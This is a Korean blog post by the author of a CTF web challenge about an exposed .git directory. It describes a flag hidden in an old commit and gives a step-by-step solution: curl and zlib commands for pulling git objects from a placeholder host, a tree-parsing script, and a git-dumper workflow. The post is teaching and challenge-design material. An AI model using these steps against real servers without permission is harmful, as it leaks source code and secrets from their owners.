---
title: "[WEB] .git 노출과 히스토리 복구 - demo"
date: 2026-12-09 10:03:00 +0900
category: Project
subcategory: SOTI CTF
tags: [Web, CTF, Git, 출제]
---

SOTI CTF에 출제한 `.git` 노출 문제입니다. "발견"만으로는 안 풀리고 과거 커밋까지 거슬러 올라가야 하는 게 포인트입니다.

## 컨셉

정식 서비스 전에 급히 올린 데모 포털입니다. 로그인·회원가입은 멀쩡히 동작하지만(함정), 배포 담당자가 `.git` 디렉터리까지 웹 루트에 함께 올려버렸습니다.

현재 배포된 코드에는 FLAG가 제거돼 있습니다. 하지만 **5개 커밋 중 두 번째 커밋(c2)의 `config.js`**에는 FLAG가 하드코딩된 채 남아 있습니다.

| # | 메시지 | config.js FLAG |
|---|---|---|
| c5 (HEAD) | 현재 개발 코드 | 없음 |
| c4 | 자잘한 버그 수정 | 없음 |
| c3 | id/pw 로그인·회원가입 기능 추가 | 없음 (여기서 환경변수로 이동) |
| c2 | 데모 배포용 설정 추가 | **있음** |
| c1 (root) | my first commit | 없음 |

커밋을 5개로 둔 건 "HEAD의 parent 하나만 보면 끝"도, "root 커밋만 보면 끝"도 안 되게 하려는 의도입니다.

## 의도된 풀이

`/.git/`는 디렉터리 리스팅이 꺼져 있어서(404) git 내부 구조를 알고 직접 접근해야 합니다.

```bash
# .git 노출 확인
curl -s http://HOST/.git/HEAD
# → ref: refs/heads/master
```

**수동 복구** — zlib 해제 헬퍼를 만들고 parent 체인을 따라 내려갑니다.

```bash
obj() { curl -s "http://HOST/.git/objects/$(echo $1|cut -c1-2)/$(echo $1|cut -c3-)" \
  | python3 -c "import sys,zlib;sys.stdout.buffer.write(zlib.decompress(sys.stdin.buffer.read()))"; }

curl -s http://HOST/.git/refs/heads/master      # 최신 커밋 해시
obj <c5> # → parent <c4>
obj <c4> # → parent <c3>
obj <c3> # → parent <c2>  ("데모 배포용 설정 추가" 가 단서)
obj <c2> # → tree <해시>
```

c2의 tree(바이너리)를 파싱해 `config.js`의 blob 해시를 찾고, 그 blob을 복원하면 FLAG가 나옵니다.

```python
raw=open('t2','rb').read(); body=raw[raw.index(b'\0')+1:]; i=0
while i<len(body):
    sp=body.index(b' ',i); z=body.index(b'\0',sp)
    print(body[i:sp].decode(), body[sp+1:z].decode(), body[z+1:z+21].hex()); i=z+21
```

**자동 복구** — git-dumper를 써도 결국 과거 커밋을 봐야 합니다.

```bash
git-dumper http://HOST/.git ./dump && cd dump
git log --oneline
grep secret config.js
# → secret: process.env.APP_SECRET || "changeme"  (HEAD엔 FLAG 없음, 함정)
git log -p -- config.js | grep secret
# → -  secret: "flag{...}"   (c2 커밋에서 등장)
```

## 언인텐 방지로 신경 쓴 것

- FLAG는 c2의 `config.js` blob에만 존재 (HEAD·root 커밋 모두 없음)
- 빌드 인자 `FLAG`로만 주입, 런타임 앱 코드는 FLAG를 참조하지 않음 → 응답/환경변수 혼입 불가
- `reflog`(`/.git/logs/HEAD`) 제거 → 커밋 목록 지름길 차단, 수동 풀이는 parent 체인 추적 필수
- 런타임 이미지에 `git` 바이너리 없음(빌드 스테이지 전용), loose object는 유지(gc 미실행)
- 로그인/회원가입에 타입혼동·프로토타입오염·IDOR 없음 (함정이지 취약점 아님)

## FLAG

빌드 타임에 `.git` 히스토리로 굽는 방식이라 **정적 플래그**입니다. (whale 동적 플래그를 못 씀) 형식은 `SOTI{...}`.
